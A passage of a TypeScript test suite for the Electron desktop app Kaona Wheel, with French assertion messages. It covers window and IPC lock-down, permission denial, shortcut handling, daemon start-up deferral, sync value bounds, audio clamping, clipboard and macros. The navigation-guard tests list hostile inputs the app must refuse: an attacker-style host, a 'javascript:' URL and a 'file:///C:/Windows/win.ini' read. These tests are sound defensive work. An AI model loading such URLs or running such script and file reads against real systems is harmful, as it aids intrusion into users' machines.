    assert.ok(
      checkBtnAt > 0 && guardAt > 0 && !dashSrc.slice(guardAt, checkBtnAt).includes("</button>") && dashSrc.slice(guardAt, checkBtnAt).includes("<button"),
      "MSIX : bouton « Vérifier les mises à jour » masqué"
    );
    assert.ok(dashSrc.includes("{!isStoreBuild && appInfo?.upToDate === false && appInfo.downloadUrl && ("), "MSIX : bouton « Installer » masqué");
    logPass("Microsoft Store (MSIX) : 0 requête de mise à jour (IPC appelé directement compris), « Mis à jour par le Microsoft Store » en 15 langues, manifeste runFullTrust avec une seule tâche de démarrage, désactivée par défaut, données dans userData");
  }

  // 4i. Window and IPC lock-down (electron/window-security.cjs, window-options.cjs)
  {
    const sec = require("../electron/window-security.cjs");
    const opts = require("../electron/window-options.cjs");
    const indexHtml = path.join(root, "dist", "index.html");
    const prodMatch = sec.createAppPageMatcher({ isDev: false, devOrigin: "http://127.0.0.1:5189", indexHtmlPath: indexHtml });
    const { pathToFileURL } = await import("node:url");
    const appUrl = pathToFileURL(indexHtml).href + "?window=studio";
    assert.equal(prodMatch(appUrl), true, "Page de l'app reconnue");
    for (const bad of ["https://evil.example/", "file:///C:/Windows/win.ini", pathToFileURL(path.join(root, "dist", "other.html")).href, "http://127.0.0.1:5189/", "", "javascript:alert(1)"]) {
      assert.equal(prodMatch(bad), false, "Refusé : " + bad);
    }
    const devMatch = sec.createAppPageMatcher({ isDev: true, devOrigin: "http://127.0.0.1:5189", indexHtmlPath: indexHtml });
    assert.equal(devMatch("http://127.0.0.1:5189/?window=overlay"), true);
    assert.equal(devMatch("http://127.0.0.1:5190/"), false);
    // Several pages (other Kaona apps have more than one window file).
    const multi = sec.createAppPageMatcher({ isDev: false, indexHtmlPath: [indexHtml, path.join(root, "dist", "overlay.html")] });
    assert.equal(multi(pathToFileURL(path.join(root, "dist", "overlay.html")).href + "#x"), true);
    assert.equal(multi(pathToFileURL(path.join(root, "dist", "autre.html")).href), false);
    assert.throws(() => sec.createAppPageMatcher({ isDev: false, indexHtmlPath: [] }), /indexHtmlPath/);
    assert.equal(sec.createAppPageMatcher({ isDev: true, indexHtmlPath: indexHtml })("http://127.0.0.1:5189/"), false, "Dev sans origine : rien n'est accepté");
    assert.match(sec.WINDOW_SECURITY_VERSION, /^\d+\.\d+\.\d+$/);

    // Navigation guards on a fake app / webContents.
    const appHandlers: Record<string, Function> = {};
    sec.installNavigationGuards({ on: (ev: string, fn: Function) => (appHandlers[ev] = fn) }, prodMatch);
    const wc: Record<string, Function> = {};
    let openHandler: Function | null = null;
    appHandlers["web-contents-created"]({}, {
      on: (ev: string, fn: Function) => (wc[ev] = fn),
      setWindowOpenHandler: (fn: Function) => (openHandler = fn),
    });
    const nav = (ev: string, url?: string) => {
      let prevented = false;
      wc[ev]({ preventDefault: () => (prevented = true) }, url);
      return prevented;
    };
    assert.equal(nav("will-navigate", "https://evil.example/"), true, "Navigation externe bloquée");
    assert.equal(nav("will-navigate", appUrl), false, "Navigation vers l'app autorisée");
    assert.equal(nav("will-redirect", "https://evil.example/"), true, "Redirection externe bloquée");
    assert.equal(nav("will-attach-webview"), true, "Webview refusée");
    assert.deepEqual(openHandler!(), { action: "deny" }, "Nouvelles fenêtres refusées");

    // IPC sender guard on a fake ipcMain.
    const registered: Record<string, Function> = {};
    const fakeIpc: any = {
      handle: (ch: string, fn: Function) => (registered["handle:" + ch] = fn),
      on: (ch: string, fn: Function) => (registered["on:" + ch] = fn),
    };
    const isTrusted = sec.installIpcSenderGuard(fakeIpc, prodMatch);
    let calls = 0;
    fakeIpc.handle("t:h", () => ++calls);
    fakeIpc.on("t:o", () => ++calls);
    const good = { senderFrame: { url: appUrl } };
    const evil = { senderFrame: { url: "https://evil.example/" } };
    assert.equal(registered["handle:t:h"](good), 1);
    assert.throws(() => registered["handle:t:h"](evil), /Untrusted IPC sender/);
    registered["on:t:o"](evil);
    assert.equal(calls, 1, "Message d'un expéditeur étranger ignoré");
    assert.equal(isTrusted({ sender: { getURL: () => appUrl } }), true, "Repli sur sender.getURL()");
    assert.equal(isTrusted({}), false);
    // A second install does not wrap twice (one check per call, same handler).
    const wrappedHandle = fakeIpc.handle;
    sec.installIpcSenderGuard(fakeIpc, prodMatch);
    assert.equal(fakeIpc.handle, wrappedHandle, "Garde IPC posée une seule fois");

    // webPreferences cannot be relaxed, on every window.
    const p = sec.secureWebPreferences("/x/preload.cjs", { nodeIntegration: true, sandbox: false, contextIsolation: false, webviewTag: true, spellcheck: false });
    assert.deepEqual(
      { ...p },
      { spellcheck: false, preload: "/x/preload.cjs", contextIsolation: true, nodeIntegration: false, sandbox: true, webviewTag: false }
    );
    const wins = [
      opts.overlayWindowOptions({ x: 0, y: 0, width: 800, height: 600 }, "/p.cjs"),
      opts.studioWindowOptions({ platform: "win32", iconPath: "i.ico", preloadPath: "/p.cjs" }),
      opts.studioWindowOptions({ platform: "darwin", iconPath: "i.png", preloadPath: "/p.cjs" }),
      opts.shelfWindowOptions({ x: 1, y: 2, width: 3, height: 4 }, "/p.cjs"),
    ];
    for (const w of wins) {
      assert.equal(w.webPreferences.sandbox, true);
      assert.equal(w.webPreferences.contextIsolation, true);
      assert.equal(w.webPreferences.nodeIntegration, false);
      assert.equal(w.webPreferences.preload, "/p.cjs");
    }
    assert.equal(wins[0].webPreferences.backgroundThrottling, false, "Overlay toujours réactif");
    assert.equal(wins[0].focusable, false, "Overlay ne vole pas le focus");
    assert.equal(wins[1].frame, false, "Studio sans cadre sous Windows");
    assert.equal(wins[2].frame, false, "Studio sans cadre sous macOS (boutons de l'app à droite)");
    assert.equal(wins[2].titleBarStyle, undefined, "Studio : plus de feux tricolores macOS");
    assert.equal(wins[0].hiddenInMissionControl, true, "Overlay absent de Mission Control");

    // Icon: .ico on Windows, PNG elsewhere, packaged copy first.
    const exists = (set: string[]) => ({ existsSync: (f: string) => set.includes(f) });
    const res = path.join("R", "app.asar.unpacked", "build");
    assert.equal(opts.getWindowIconPath({ resourcesPath: "R", rootDir: "S", moduleDir: "M", platform: "win32", fs: exists([path.join(res, "icon.ico"), path.join("S", "build", "icon.ico")]) }), path.join(res, "icon.ico"));
    assert.equal(opts.getWindowIconPath({ resourcesPath: "R", rootDir: "S", moduleDir: "M", platform: "linux", fs: exists([path.join(res, "icon.ico"), path.join("S", "build", "icon.png")]) }), path.join("S", "build", "icon.png"));
    assert.equal(opts.getWindowIconPath({ resourcesPath: "", rootDir: "S", moduleDir: "M", platform: "darwin", fs: exists([]) }), path.join("M", "icon.png"));

    // Page loading.
    const loads: unknown[] = [];
    const fakeWin = { loadURL: (u: string) => loads.push(u), loadFile: (f: string, o: unknown) => loads.push([f, o]) };
    opts.loadWindowView(fakeWin, "overlay", { isDev: true, devOrigin: "http://127.0.0.1:5189", indexHtmlPath: indexHtml });
    opts.loadWindowView(fakeWin, "studio", { isDev: false, devOrigin: "http://127.0.0.1:5189", indexHtmlPath: indexHtml });
    assert.deepEqual(loads, ["http://127.0.0.1:5189/?window=overlay", [indexHtml, { query: { window: "studio" } }]]);
    logPass("Fenêtres (electron/window-security.cjs, window-options.cjs) : navigation, IPC, webPreferences verrouillées, icône, chargement");
  }

  // 4i-bis. Shortcuts without a native daemon follow the configuration at once.
  {
    const { toAccelerator, createFallbackShortcuts } = createRequire(import.meta.url)("../electron/fallback-shortcuts.cjs");
    assert.equal(toAccelerator({ kind: "key", key: "Space", alt: true }), "Alt+Space");
    assert.equal(toAccelerator({ kind: "key", key: "ArrowUp", ctrl: true, shift: true, win: true }), "Control+Shift+Super+Up");
    assert.equal(toAccelerator({ kind: "key", key: ";", ctrl: true }), "Control+;");
    assert.equal(toAccelerator({ kind: "mouse", key: "F14" }), null);
    assert.equal(toAccelerator({ kind: "key", key: "Key10" }), null);

    const live = new Set<string>();
    let registrations = 0;
    const shortcuts = createFallbackShortcuts({
      globalShortcut: {
        register: (acc: string) => (registrations++, live.add(acc), true),
        unregister: (acc: string) => live.delete(acc),
      },
      onTrigger: () => {},
    });
    const cfg = { trigger: { kind: "key", key: "Space", alt: true }, secondaryTrigger: { enabled: false, kind: "key", key: "F14" } };
    shortcuts.apply(cfg);
    assert.deepEqual([...live], ["Alt+Space", "F14"], "Alt+Space par défaut, et F14 seul comme dans les trois démons");
    shortcuts.apply({ ...cfg });
    assert.equal(registrations, 2, "Raccourci inchangé : pas de réenregistrement");
    shortcuts.apply({ ...cfg, trigger: { kind: "key", key: "K", ctrl: true, alt: true } });
    assert.deepEqual([...live], ["Control+Alt+K", "F14"], "L'ancien raccourci est libéré, le nouveau actif");
    shortcuts.apply({ ...cfg, secondaryTrigger: { enabled: true, kind: "key", key: "F9" } });
    assert.deepEqual([...live].sort(), ["Alt+Space", "F14", "F9"]);
    shortcuts.apply({ ...cfg, paused: true });
    assert.equal(live.size, 0, "Pause : aucun raccourci retenu");
    const mouse = { kind: "mouse", mouseButton: "Mouse5" };
    shortcuts.apply({ ...cfg, trigger: mouse });
    assert.deepEqual([...live], ["Alt+Space", "F14"], "Déclencheur à la souris sans démon : Alt+Space reste actif");
    shortcuts.apply({ trigger: mouse, secondaryTrigger: { enabled: true, kind: "key", key: "F9" } });
    assert.deepEqual([...live], ["F9", "F14"], "Un second déclencheur au clavier suffit : pas de repli");
    shortcuts.apply({ ...cfg, trigger: { kind: "key", key: "Key10" } });
    assert.deepEqual([...live], ["Alt+Space", "F14"], "Touche inconnue d'Electron : Alt+Space");
    shortcuts.apply({ ...cfg, trigger: mouse, paused: true });
    assert.equal(live.size, 0, "Pause : pas de repli non plus");
    shortcuts.apply(cfg);
    shortcuts.release();
    assert.equal(live.size, 0);
    logPass("Raccourcis de repli (electron/fallback-shortcuts.cjs) : appliqués à chaud, ancien libéré");
  }

  // 4i-ter. Default shortcut, no hook before a user action on a first run, build parity.
  {
    const req = createRequire(import.meta.url);
    const { needsNativeHook, createHookDeferral } = req("../electron/hook-deferral.cjs");
    const { wantedAccelerators } = req("../electron/fallback-shortcuts.cjs");
    const ds = req("../electron/default-config.cjs").DEFAULT_CONFIG.settings;

    // 1. Default shortcut: Alt+Space on every keyboard, F14 still recognized everywhere.
    assert.deepEqual(
      { kind: ds.trigger.kind, mouseButton: ds.trigger.mouseButton },
      { kind: "key", mouseButton: "Mouse5" },
      "1re installation : Alt+Espace (Option+Espace sur macOS)"
    );
    assert.equal(ds.secondaryTrigger.enabled, false, "Second déclencheur désactivé par défaut");
    assert.equal(ds.onboardingCompleted, false);
    assert.deepEqual(wantedAccelerators(ds), ["Alt+Space", "F14"], "Sans démon : Alt+Space et F14");
    assert.ok(hookCsSrc.includes("bool isUniversalThumbF14 = (vk == 0x7D);"), "Windows : F14 seul ouvre la roue");
    assert.ok(fs.readFileSync(path.join(root, "native", "wheel-hook-macos.swift"), "utf8").includes("let isUniversalF14 = (kc == 107)"), "macOS : F14 seul ouvre la roue");
    assert.ok(fs.readFileSync(path.join(root, "native", "wheel-hook-linux.py"), "utf8").includes("is_universal_f14 = code == KEY_F14"), "Linux : F14 seul ouvre la roue");

    // Hold chord (modifiers only) through the native hook, the old default moves to the new ones.
    assert.ok(hookCsSrc.includes("private static void ChordTrack(") && hookCsSrc.includes("_chordHoldMs") && hookCsSrc.includes("ChordMaskRelease();") && hookCsSrc.includes('_secondaryKind == "mods"'), "Windows : accord de modificateurs maintenu par le crochet natif, troisième touche annule, Démarrer masqué");
    const { usesWindowsKey } = req("../electron/default-config.cjs");
    assert.equal(usesWindowsKey({ kind: "mods", alt: true, win: true }), true, "Un raccourci avec la touche Windows est reconnu comme réservé");
    assert.equal(usesWindowsKey({ kind: "key", key: "Space", alt: true }), false, "Un raccourci choisi n'est jamais migré");
    assert.ok(!fs.readFileSync(path.join(root, "src", "core", "actionCatalog.ts"), "utf8").includes("Ctrl+Shift+Alt"), "Plus de mention de l'ancien mains libres de Flow");

    assert.ok(/tray\.setToolTip\("Kaona Wheel"\);/.test(fs.readFileSync(path.join(root, "electron", "main.cjs"), "utf8")), "Zone de notification : infobulle « Kaona Wheel » seulement");
    // 2. First run: the daemon waits for a user action (Windows and macOS).
    assert.equal(needsNativeHook(ds), false, "Configuration de 1re installation : pas besoin du démon tout de suite");
    assert.equal(needsNativeHook({ ...ds, onboardingCompleted: true }), true, "Accueil terminé : démon au démarrage, comme avant");
    assert.equal(needsNativeHook({ ...ds, trigger: { kind: "mouse", mouseButton: "Mouse5" } }), true, "Bouton de souris : démon");
    assert.equal(needsNativeHook({ ...ds, secondaryTrigger: { enabled: true, kind: "mouse", mouseButton: "Mouse4" } }), true);
    assert.equal(needsNativeHook({ ...ds, secondaryTrigger: { enabled: true, kind: "key", key: "F9" } }), false);
    assert.equal(needsNativeHook({ ...ds, trigger: { kind: "key", key: "Key10" } }), true, "Touche inconnue d'Electron : démon");
    assert.equal(needsNativeHook({ ...ds, thumbChordsEnabled: true }), true);
    assert.equal(needsNativeHook(null), true);
    assert.equal(createHookDeferral({ settings: ds, platform: "darwin" }).isDeferred(), true);
    assert.equal(createHookDeferral({ settings: ds, platform: "linux" }).isDeferred(), false, "Linux (Wayland sans globalShortcut) : inchangé");
    const deferral = createHookDeferral({ settings: ds, platform: "win32" });
    assert.equal(deferral.isDeferred(), true);
    assert.equal(deferral.update({ ...ds }), false, "Même configuration : toujours en attente");
    assert.equal(deferral.update({ ...ds, onboardingCompleted: true }), true, "Accueil terminé : le démon démarre");
    assert.equal(deferral.isDeferred(), false);
    assert.equal(deferral.release(), false, "Une seule fois");
    assert.equal(deferral.update({ ...ds }), false, "Jamais remis en attente");
    const pressed = createHookDeferral({ settings: ds, platform: "win32" });
    assert.equal(pressed.release(), true);
    assert.equal(pressed.release(), false);

    // Wiring in main.cjs: one latch in startNativeDaemon, which the watchdog,
    // the restarts, wake-up and second-instance all go through.
    const mainSrc = fs.readFileSync(path.join(root, "electron", "main.cjs"), "utf8");
    const startFn = mainSrc.slice(mainSrc.indexOf("function startNativeDaemon()"), mainSrc.indexOf("function notifyDaemonRefused("));
    assert.ok(startFn.includes("if (hookDeferral && hookDeferral.isDeferred()) {") && startFn.indexOf("hookDeferral.isDeferred()") < startFn.indexOf("resolveNativeDaemonCommand()"), "Verrou avant toute résolution ou lancement du démon");
    assert.ok(!/spawn\(daemonSpec|spawnNativeDaemon\(/.test(mainSrc.slice(0, mainSrc.indexOf("function startNativeDaemon()"))), "Aucun lancement du démon en dehors de startNativeDaemon");
    const spawnCalls = (src: string) => (src.match(/(?<!function )spawnNativeDaemon\((?:daemonSpec|result\.spec)\)/g) || []).length;
    assert.ok(spawnCalls(startFn) === 2 && spawnCalls(mainSrc) === 2, "Les deux lancements sont dans startNativeDaemon, après le verrou");
    const boot = mainSrc.slice(mainSrc.indexOf("app.whenReady().then("));
    assert.ok(boot.indexOf("currentConfig = loadConfig();") < boot.indexOf("hookDeferral = createHookDeferral({ settings: currentConfig.settings, platform: process.platform });") && boot.indexOf("hookDeferral = createHookDeferral(") < boot.indexOf("startNativeDaemon();"), "Verrou posé avant le premier démarrage");
    const syncFn = mainSrc.slice(mainSrc.indexOf("function syncDaemonConfig()"), mainSrc.indexOf("function startNativeDaemon()"));
    assert.ok(syncFn.includes("if (hookDeferral && hookDeferral.update(s)) startNativeDaemon();"), "Configuration enregistrée (accueil, souris) : le démon démarre");
    const fallbackBlock = mainSrc.slice(mainSrc.indexOf("const fallbackShortcuts = createFallbackShortcuts({"), mainSrc.indexOf("function enableFallbackShortcuts()"));
    assert.ok(fallbackBlock.includes("releaseNativeHook();"), "1re pression : le démon prend le relais");
    assert.ok(mainSrc.includes("(acc) => acc !== UNIVERSAL_ACCELERATOR && !registered.includes(acc)") && mainSrc.includes("if (missing.length > 0 && hookDeferral && hookDeferral.isDeferred()) {"), "Raccourci pris par une autre appli (PowerToys, Gemini) : le démon démarre quand même");
    assert.ok(mainSrc.includes("sendToDaemon: sendToDaemonForUser,") && mainSrc.includes('sendToDaemonForUser({ cmd: "emit_bind_key", key, seconds });'), "Capture de touche, macros et F14 Logi : le démon démarre et reçoit la commande");
    assert.ok(/startDaemon: async \(\) => \{\s+releaseNativeHook\(\);/.test(mainSrc), "Demande de permission : le démon démarre");

    // Kaona Speech and Logi Options+ are read only when the Studio asks.
    const readyCase = mainSrc.slice(mainSrc.indexOf('case "ready":'), mainSrc.indexOf('case "trigger_down":'));
    assert.ok(readyCase.length > 100 && readyCase.split("safeInspectLogi(").length === 2 && /if \(logiInspectAgainOnReady\) \{\s+logiInspectAgainOnReady = false;/.test(readyCase), "au démarrage du démon, lecture des bases Logi / Kaona Speech seulement si elle avait été demandée avant");
    assert.ok(/logiSyncComplete = withDaemon;\s+logiInspectAgainOnReady = !withDaemon;/.test(mainSrc), "relecture seulement d'une demande faite sans démon");
    assert.ok(mainSrc.includes("const ks = (await kaonaSpeechShortcutsOnDemand()) || {};") && mainSrc.includes("const ks = await kaonaSpeechShortcutsOnDemand();"), "raccourcis Kaona Speech lus au premier usage");
    const readyHandler = mainSrc.slice(mainSrc.indexOf('case "ready":'), mainSrc.indexOf('sendToDaemon({ cmd: "get_audio" });', mainSrc.indexOf('case "ready":')));
    assert.ok(readyHandler.includes('if (liveState.overlayOpen) {') && readyHandler.includes('cmd: "wheel_state", open: true'), "Démon prêt pendant que la roue est ouverte : il le sait (Échap, touches)");
    assert.ok(/if \(isDaemonStartPending\(\)\) \{\s+releaseNativeHook\(\);\s+await waitForDaemonReady\(\);\s+\}\s+return executeWheelAction\(action, context\);/.test(mainSrc), "Action choisie juste après la 1re pression : attend le démon");
    assert.ok(/requestMacPermission: async \(kind\) => \{[\s\S]{0,200}releaseNativeHook\(\);/.test(mainSrc), "macOS : demande de permission, le démon démarre");
    const { KAONA_SPEECH_SHORTCUTS_SQL, KAONA_SPEECH_SHORTCUT_KEYS } = req("../electron/logi-importer.cjs");
    assert.equal(KAONA_SPEECH_SHORTCUT_KEYS.length, 7);
    assert.ok(KAONA_SPEECH_SHORTCUTS_SQL.startsWith("SELECT key, value FROM settings WHERE key IN ('shortcut_ptt', "), "les 7 clés de raccourcis seulement");
    assert.ok(mainSrc.includes('const ALLOWED_SQLITE_QUERIES = new Set([KAONA_SPEECH_SHORTCUTS_SQL, "SELECT file FROM data LIMIT 1"]);') && !mainSrc.includes('"SELECT key, value FROM settings"'), "la table entière n'est plus autorisée");

    // Cloud Sync values bounded.
    const { dropFutureEntries, MAX_REMOTE_CLOCK_SKEW_MS } = req("../electron/kaona-sync.cjs");
    const now = 1_800_000_000_000;
    const kept = dropFutureEntries(
      {
        ok: { v: 1, at: now - 5 },
        skew: { v: 2, at: now + 60_000 },
        future: { v: 3, at: now + MAX_REMOTE_CLOCK_SKEW_MS + 1 },
        huge: { v: 4, at: Number.MAX_SAFE_INTEGER },
        nan: { v: 5, at: Number.NaN },
        neg: { v: 6, at: -1 },
        none: { v: 7 },
        bad: null,
      },
      now
    );
    assert.deepEqual(Object.keys(kept).sort(), ["ok", "skew"], "horodatage dans le futur (au-delà de 24 h) refusé");
    const guardMod = req("../electron/config-guard.cjs");
    assert.deepEqual(guardMod.sanitizeImportedSettings({ wheelScale: 40, soundVolume: -3 }), { wheelScale: 2, soundVolume: 0 }, "échelle et volume bornés");
    assert.deepEqual(guardMod.sanitizeImportedSettings({ wheelScale: 1.1, soundVolume: 0.5 }), { wheelScale: 1.1, soundVolume: 0.5 });
    const syncSrc = fs.readFileSync(path.join(root, "electron", "kaona-sync.cjs"), "utf8");
    assert.ok(syncSrc.includes("{ wheelScale: clean.wheelScale }") && syncSrc.includes("{ soundVolume: clean.soundVolume }") && !syncSrc.includes("wheelScale: p.wheelScale"), "le cloud passe par les mêmes bornes");
    assert.ok(syncSrc.includes("dropFutureEntries((remoteRes && remoteRes.values) || {}, Date.now())"), "filtre appliqué à la lecture distante");
    assert.ok(syncSrc.includes("(pr) => pr && (pr.isDefault || pr.id === \"global\" || !currentCfg.deletedProfileIds.includes(pr.id))"), "profil par défaut protégé dans les deux branches de suppression");

    // no web permission, DevTools closed in the installed app.
    const { denyWebPermissions, installNavigationGuards } = req("../electron/window-security.cjs");
    let requestHandler: Function | null = null;
    let checkHandler: Function | null = null;
    let deviceHandler: Function | null = null;
    denyWebPermissions({
      setPermissionRequestHandler: (fn: Function) => (requestHandler = fn),
      setPermissionCheckHandler: (fn: Function) => (checkHandler = fn),
      setDevicePermissionHandler: (fn: Function) => (deviceHandler = fn),
    });
    for (const perm of ["media", "geolocation", "notifications", "midiSysex", "hid", "clipboard-read", "fullscreen", "openExternal"]) {
      let granted: boolean | null = null;
      requestHandler!(null, perm, (ok: boolean) => (granted = ok));
      assert.equal(granted, false, `permission « ${perm} » refusée`);
      assert.equal(checkHandler!(null, perm), false);
    }
    let writeOk: boolean | null = null;
    requestHandler!(null, "clipboard-sanitized-write", (ok: boolean) => (writeOk = ok));
    assert.equal(writeOk, true, "Écriture dans le presse-papiers conservée");
    assert.equal(deviceHandler!(), false);
    const devtoolsRun = (allowDevTools: boolean) => {
      let onCreated: Function | null = null;
      installNavigationGuards({ on: (_ev: string, fn: Function) => (onCreated = fn) }, () => true, { allowDevTools });
      const listeners: Record<string, Function> = {};
      let closed = 0;
      onCreated!({}, { on: (ev: string, fn: Function) => (listeners[ev] = fn), setWindowOpenHandler: () => {}, closeDevTools: () => (closed += 1) });
      if (listeners["devtools-opened"]) listeners["devtools-opened"]();
      return closed;
    };
    assert.equal(devtoolsRun(false), 1, "DevTools refermés dans l'appli installée");
    assert.equal(devtoolsRun(true), 0, "Développement : DevTools disponibles");

    // Build parity: --no-kill leaves the running and the installed app alone.
    const buildWin = fs.readFileSync(path.join(root, "scripts", "build-windows-installer.mjs"), "utf8");
    assert.ok(buildWin.includes('const noSync = noKill || process.argv.includes("--no-sync");'), "--no-kill implique --no-sync");
    const syncAt = buildWin.indexOf("fs.cpSync(unpackedDir, installedRootDir");
    assert.ok(syncAt > 0 && buildWin.lastIndexOf("if (noSync) {", syncAt) > 0 && buildWin.lastIndexOf("} else {", syncAt) > buildWin.lastIndexOf("if (noSync) {", syncAt), "Copie vers l'appli installée seulement sans --no-kill / --no-sync");
    // Linux: Electron has no asar integrity check there (macOS and Windows only).
    const fusesLinux = fs.readFileSync(path.join(root, "scripts", "apply-fuses.mjs"), "utf8");
    assert.ok(fusesLinux.includes('const integrity = mode === "macos";') && fusesLinux.includes("Linux: not compatible."), "Linux : intégrité app.asar non prise en charge par Electron, documenté");

    logPass("Alt+Espace par défaut et F14 partout, démon attendu au 1er lancement, build --no-kill");
  }

  // 4j. IPC by domain (electron/ipc/*.cjs)
  {
    const makeIpc = () => {
      const h: Record<string, Function> = {};
      return { h, ipc: { handle: (ch: string, fn: Function) => (h[ch] = fn), on: (ch: string, fn: Function) => (h[ch] = fn) } };
    };

    // Window buttons.
    {
      const { registerWindowIpc } = require("../electron/ipc/window-ipc.cjs");
      const { h, ipc } = makeIpc();
      let maximized = false;
      const log: string[] = [];
      let win: any = {
        isDestroyed: () => false,
        isMaximized: () => maximized,
        maximize: () => (maximized = true),
        unmaximize: () => (maximized = false),
        minimize: () => log.push("min"),
        close: () => log.push("close"),
      };
      let quitOnClose = false;
      registerWindowIpc(ipc, { getStudioWindow: () => win, shouldQuitOnClose: () => quitOnClose, quitApp: () => log.push("quit") });
      assert.equal(h["win:toggleMaximize"](), true);
      assert.equal(h["win:isMaximized"](), true);
      assert.equal(h["win:toggleMaximize"](), false);
      h["win:minimize"]();
      h["win:close"]();
      quitOnClose = true;
      h["win:close"]();
      assert.deepEqual(log, ["min", "close", "quit"], "Fermer : cache le Studio, ou quitte si choisi");
      win = null;
      assert.equal(h["win:isMaximized"](), false, "Sans Studio : rien ne plante");
      assert.equal(h["win:toggleMaximize"](), false);
    }

    // Audio: values from the window are clamped before reaching the daemon.
    {
      const { registerAudioIpc } = require("../electron/ipc/audio-ipc.cjs");
      const { h, ipc } = makeIpc();
      const sent: any[] = [];
      const requested: any[] = [];
      const liveState: any = { audio: { volume: 50 }, audioDevices: { outputs: [], inputs: [] }, audioSessions: [], lastForeground: { pid: 42, exeName: "spotify.exe" } };
      registerAudioIpc(ipc, {
        sendToDaemon: (c: any) => sent.push(c),
        requestFromDaemon: async (c: any) => {
          requested.push(c);
          if (c.cmd === "list_audio_devices") return { outputs: [{ id: "o1" }] };
          if (c.cmd === "cycle_audio_device") return { switched: { ok: true, name: "Casque" } };
          if (c.cmd === "set_app_volume") return { ok: true, volume: c.volume, muted: false };
          return { ok: true };
        },
        liveState,
      });
      h["audio:setVolume"]({}, 250);
      h["audio:setVolume"]({}, -3);
      h["audio:setVolume"]({}, "abc");
      assert.deepEqual(sent, [{ cmd: "set_volume", volume: 100 }, { cmd: "set_volume", volume: 0 }], "Volume borné, valeur invalide ignorée");
      assert.equal(liveState.audio.volume, 0);
      assert.deepEqual(await h["audio:listDevices"](), { outputs: [{ id: "o1" }], inputs: [] });
      assert.deepEqual(await h["audio:cycleDevice"]({}, "nimporte"), { ok: true, name: "Casque" });
      assert.equal(requested.at(-1).flow, "render", "Flux inconnu : sortie");
      await h["audio:setDevice"]({}, { deviceId: "x".repeat(1000), flow: "capture" });
      assert.equal(requested.at(-1).deviceId.length, 400);
      assert.equal(requested.at(-1).flow, "capture");
      const appVol = await h["audio:setAppVolume"]({}, { volume: 180, delta: 5000 });
      assert.deepEqual(requested.at(-1), { cmd: "set_app_volume", pid: 42, exeName: "spotify.exe", volume: 100, delta: 100 }, "Application au premier plan par défaut, valeurs bornées");
      assert.equal(appVol.ok, true);
    }

    // Clipboard: pin order, delete and clear keep pinned entries, paste writes then pastes.
    {
      const { registerClipboardIpc } = require("../electron/ipc/clipboard-ipc.cjs");
      const { h, ipc } = makeIpc();
      let items: any[] = [
        { id: "a", kind: "text", text: "A" },
        { id: "b", kind: "text", text: "B" },
        { id: "c", kind: "image", imagePath: "/img/c.png", imageDataUrl: "data:image/png;base64,AA" },
      ];
      const events: string[] = [];
      let suppressed = 0;
      registerClipboardIpc(ipc, {
        getItems: () => items,
        setItems: (v: any[]) => (items = v),
        persist: () => events.push("persist"),
        pruneImages: () => events.push("prune"),
        broadcast: (ch: string) => events.push(ch),
        readImageFile: async () => null,
        imageFromDataUrl: () => ({ isEmpty: () => false, tag: "fromDataUrl" }),
        fileExists: () => true,
        clip: {
          writeText: async (t: string) => events.push("text:" + t),
          writeImage: async (img: any) => events.push("image:" + img.tag),
        },
        suppressWatchUntil: (t: number) => (suppressed = t),
        pasteToTarget: () => events.push("paste"),
      });
      assert.deepEqual(h["clipboard:togglePin"]({}, "b").map((i: any) => i.id), ["b", "a", "c"], "Épinglé en tête");
      assert.deepEqual(events.splice(0), ["persist", "clipboard:updated"]);
      assert.deepEqual(h["clipboard:delete"]({}, "a").map((i: any) => i.id), ["b", "c"]);
      assert.deepEqual(events.splice(0), ["persist", "prune", "clipboard:updated"], "Suppression : images orphelines nettoyées");
      assert.deepEqual(await h["clipboard:paste"]({}, "c"), { ok: true });
      assert.deepEqual(events.splice(0), ["image:fromDataUrl", "paste"], "Image illisible sur disque : repli sur la miniature");
      assert.ok(suppressed > Date.now(), "La copie faite par l'app n'est pas reprise par la surveillance");
      assert.deepEqual(await h["clipboard:paste"]({}, "inconnu"), { ok: false });
      assert.deepEqual(h["clipboard:clear"]().map((i: any) => i.id), ["b"], "Effacer garde les épinglés");
      assert.equal(h["clipboard:list"](), items);
    }

    // Kaona account: clean answers before sync starts, then delegation.
    {
      const { registerAccountIpc } = require("../electron/ipc/account-ipc.cjs");
      const { h, ipc } = makeIpc();
      let sync: any = null;
      registerAccountIpc(ipc, { getSync: () => sync });
      assert.equal(h["kaonaAccount:getState"]().signedIn, false);
      assert.deepEqual(h["kaonaAccount:syncNow"](), { ok: false, error: "Sync non initialisé" });
      assert.deepEqual(h["kaonaAccount:signOut"](), { ok: true }, "Se déconnecter sans sync : rien à faire");
      const calls: unknown[] = [];
      sync = {
        getState: () => ({ signedIn: true }),
        verifyMagicCode: (email: string, code: string) => (calls.push([email, code]), { ok: true }),
        syncNow: (why: string) => (calls.push(why), { ok: true }),
        grantConsent: () => (calls.push("consent"), { ok: true }),
      };
      assert.equal(h["kaonaAccount:getState"]().signedIn, true);
      h["kaonaAccount:verifyCode"]({}, { email: "a@b.c", code: "123456" });
      h["kaonaAccount:verifyCode"]({}, null);
      h["kaonaAccount:syncNow"]();
      h["kaonaAccount:grantConsent"]();
      assert.deepEqual(calls, [["a@b.c", "123456"], [null, null], "manual", "consent"]);
    }

    // Macros: recording stops by itself, an unapproved macro never runs.
    {
      const { registerMacroIpc } = require("../electron/ipc/macro-ipc.cjs");
      const { h, ipc } = makeIpc();
      const sent: string[] = [];
      const toasts: unknown[] = [];
      const pending: Function[] = [];
      let approved = false;
      let ran = 0;
      let aborted = 0;
      const api = registerMacroIpc(ipc, {
        sendToDaemon: (c: any) => sent.push(c.cmd),
        broadcast: (_ch: string, payload: unknown) => toasts.push(payload),
        msgLocale: (fr: string) => fr,
        ensureMacroApproved: async () => approved,
        runMacro: async () => void ran++,
        abortJsMacro: () => void aborted++,
        maxRecordMs: 60000,
        timers: { setTimeout: (fn: Function) => (pending.push(fn), pending.length), clearTimeout: (id: number) => (pending[id - 1] = () => {}) },
      });
      assert.deepEqual(h["macro:recordStart"]({}, 1), { ok: true, maxMs: 60000 });
      pending[0]();
      assert.deepEqual(sent, ["record_start", "record_stop"], "Arrêt automatique après la durée maximale");
      assert.equal(toasts.length, 1);
      h["macro:recordStart"]({}, 0);
      api.clearRecordingLimit();
      pending[1]();
      assert.deepEqual(sent, ["record_start", "record_stop", "record_start"], "Arrêt par le daemon : plus de minuterie");
      assert.deepEqual(await h["macro:run"]({}, { steps: [] }), { ok: false, blocked: true });
      assert.equal(ran, 0, "Macro non approuvée : pas exécutée");
